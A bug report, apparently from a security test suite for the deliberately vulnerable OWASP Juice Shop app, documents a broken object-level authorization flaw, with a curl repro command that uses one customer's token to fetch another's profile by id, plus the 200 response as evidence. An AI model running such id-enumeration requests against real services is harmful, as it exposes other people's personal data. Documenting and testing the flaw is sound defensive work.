# JS-004 A customer can read another customer's profile

| Field       | Value                                                                                                                      |
| ----------- | -------------------------------------------------------------------------------------------------------------------------- |
| Severity    | S2 Major                                                                                                                   |
| Priority    | P2                                                                                                                         |
| Status      | Known (by design)                                                                                                          |
| Story       | US-28                                                                                                                      |
| OWASP       | A01:2025 Broken Access Control · API1:2023 Broken Object Level Authorization                                               |
| Environment | Juice Shop 20.2.0, `bkimminich/juice-shop:v20.2.0@sha256:8739101ade29358abb5469ee66ae78e582c97ed0a5543a4ad102e5fa5193526b` |
| Tracked by  | `targets/juice-shop/tests/api/access-control.spec.ts` (`DEFECTS.userRead`)                                                 |

## Preconditions

Two signed-in customers, A and B.

## Steps to reproduce

```bash
source docs/bugs/repro-env.sh
curl -s -w '\nHTTP %{http_code}\n' "$BASE/api/Users/$ID_B" -H "Authorization: Bearer $TOKEN_A"
```

## Expected

HTTP 403 (or 404) for any id other than the caller's own.

## Actual

HTTP 200 with customer B's profile: e-mail, role, last login IP and timestamps.

## Evidence

```text
{"status":"success","data":{"id":59,"username":"","email":"sg+forkc-3-b@shopguard.test","role":"customer","deluxeToken":"","lastLoginIp":"0.0.0.0","profileImage":"/assets/public/images/uploads/default.svg","isActive":true,"createdAt":"2026-12-07T12:24:56.272Z","updatedAt":"2026-12-07T12:24:56.272Z","deletedAt":null}}
HTTP 200
```

## Impact

Personal data of any customer is one sequential id away. Lower severity than [JS-003](JS-003-user-list-exposed.md)
only because it exposes one record per request.
